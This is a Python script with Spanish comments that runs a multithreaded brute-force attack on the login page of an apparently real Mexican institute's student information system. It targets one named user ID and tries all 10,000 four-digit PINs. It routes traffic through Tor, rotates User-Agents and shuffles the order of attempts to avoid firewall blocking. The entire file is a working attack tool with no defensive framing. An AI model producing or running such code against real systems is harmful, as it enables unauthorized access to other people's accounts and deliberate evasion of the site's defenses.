import requests
import random
import time
import sys
import concurrent.futures
import threading
import urllib3

# Desactivar advertencias si no usas verificación SSL
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Lista de User-Agents para rotar
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0',
    'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36'
]

# Configuración de Tor
TOR_PROXY = {
    'http': 'socks5://127.0.0.1:9050',
    'https': 'socks5://127.0.0.1:9050'
}

login_url = 'http://sii.cuautla.tecnm.mx/acceso.php'
usuario = '25680272' # CAMBIAR AL USUARIO QUE DESEES PROBAR
MAX_WORKERS = 15     # Cantidad de hilos paralelos (10 es un buen balance para Tor)

# Variables globales para control de hilos
encontrado = False
password_correcta = None
intentos_globales = 0
inicio_tiempo = 0
print_lock = threading.Lock()

def obtener_ip_tor(session):    
    try:
        r = session.get('https://check.torproject.org/api/ip', timeout=10)
        ip = r.json().get('IP', 'Desconocida')
        print(f"[+] Tor activo - IP de salida: {ip}")
        return ip
    except Exception as e:
        print(f"[-] No se pudo verificar Tor: {e}")
        print("[!] Asegúrate de que Tor esté corriendo: sudo systemctl start tor")
        sys.exit(1)

def probar_pin(pin_num, session):
    global encontrado, password_correcta, intentos_globales
    
    # Si otro hilo ya encontró la contraseña, salir
    if encontrado:
        return
        
    pin_str = f"{pin_num:04d}" # Formato 0000 a 9999
    
    headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': random.choice(USER_AGENTS),
        'Origin': 'http://sii.cuautla.tecnm.mx',
        'Referer': 'http://sii.cuautla.tecnm.mx/acceso.php',
        'Connection': 'keep-alive'
    }
    
    payload = {
        'tipo': 'a',
        'usuario': usuario,
        'contrasena': pin_str
    }
    
    try:
        tiempo_inicio_req = time.time()
        # allow_redirects=False es más rápido. Si es válido, responderá con 302 Redirection
        response = session.post(
            login_url,
            headers=headers,
            data=payload,
            timeout=10,
            allow_redirects=False 
        )
        tiempo_respuesta = time.time() - tiempo_inicio_req
        
        with print_lock:
            intentos_globales += 1
            
            # DEBUG: Ver qué devuelve realmente el servidor en el primer intento
            if intentos_globales <= 3:
                print(f"\n[DEBUG] Respuesta del servidor para el intento {intentos_globales} (PIN {pin_str}):")
                print(f"[DEBUG] Código de estado HTTP: {response.status_code}")
                if 'Location' in response.headers:
                    print(f"[DEBUG] Redirige a: {response.headers.get('Location')}")
                if response.status_code == 200:
                    print(f"[DEBUG] Fragmento del HTML devuelto:\n{response.text[:300].strip()}...\n")
                print("-" * 50 + "\n")

            # El servidor devuelve 200 y la cadena "Datos incorrectos" cuando falla
            exito = "Datos incorrectos" not in response.text
            
            if exito:
                encontrado = True
                password_correcta = pin_str
                print(f"\n{'='*50}")
                print(f"✅ ¡ÉXITO! Redirigido a: {response.headers.get('Location')}")
                print(f"🎉 CONTRASEÑA ENCONTRADA: {pin_str}")
                print(f"⏱️ Tiempo respuesta: {tiempo_respuesta:.2f}s")
                print(f"{'='*50}\n")
            else:
                # Omitimos imprimir cada intento fallido en paralelo para no saturar la terminal, 
                # pero mostramos progreso cada 50 intentos
                if intentos_globales % 50 == 0:
                    elapsed = time.time() - inicio_tiempo
                    tasa = intentos_globales / elapsed
                    print(f"📊 Intentos: {intentos_globales} | Último probado: {pin_str} | Tasa: {tasa:.2f} req/s")
                    
    except requests.exceptions.RequestException:
        # En multihilo, ignoramos errores de timeout silenciosamente para no spam.
        # Si quieres verlos, descomenta la siguiente línea:
        # print(f"❌ Error probando {pin_str}")
        pass

def main():
    global inicio_tiempo
    
    print("[*] Iniciando ataque de fuerza bruta ACELERADO (Multihilo) a través de Tor...")
    print(f"[*] Objetivo: {login_url}")
    print(f"[*] Usuario: {usuario}")
    print(f"[*] Hilos concurrentes: {MAX_WORKERS}")
    print("-" * 50)

    session = requests.Session()
    session.proxies.update(TOR_PROXY)
    
    obtener_ip_tor(session)
    
    inicio_tiempo = time.time()
    
    # Creamos una lista aleatoria de todos los pines (del 0000 al 9999)
    # Como es 100% aleatorio, probar en orden o desordenado da igual probabilísticamente,
    # pero desordenado evita bloqueos secuenciales de firewall
    pines_a_probar = list(range(10000))
    random.shuffle(pines_a_probar)
    
    try:
        # ThreadPoolExecutor maneja la concurrencia
        with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
            # Enviamos todos los pines al pool de hilos
            futuros = [executor.submit(probar_pin, pin, session) for pin in pines_a_probar]
            
            # Esperamos a que terminen o que alguien cambie la bandera "encontrado"
            for futuro in concurrent.futures.as_completed(futuros):
                if encontrado:
                    # Cancelar los hilos pendientes si ya se encontró
                    executor.shutdown(wait=False, cancel_futures=True)
                    break
                    
    except KeyboardInterrupt:
        print("\n\n⚠️ Script detenido por el usuario (Ctrl+C)")
        sys.exit(0)
        
    tiempo_total = time.time() - inicio_tiempo
    
    if not encontrado:
        print("\n❌ Se agotaron los intentos y no se encontró el PIN.")
        
    print(f"\n📊 RESUMEN FINAL:")
    print(f"   Intentos totales realizados: {intentos_globales}")
    print(f"   Tiempo total: {tiempo_total:.2f} segundos")
    if tiempo_total > 0:
        print(f"   Tasa promedio: {intentos_globales/tiempo_total:.2f} req/s")

if __name__ == '__main__':
    main()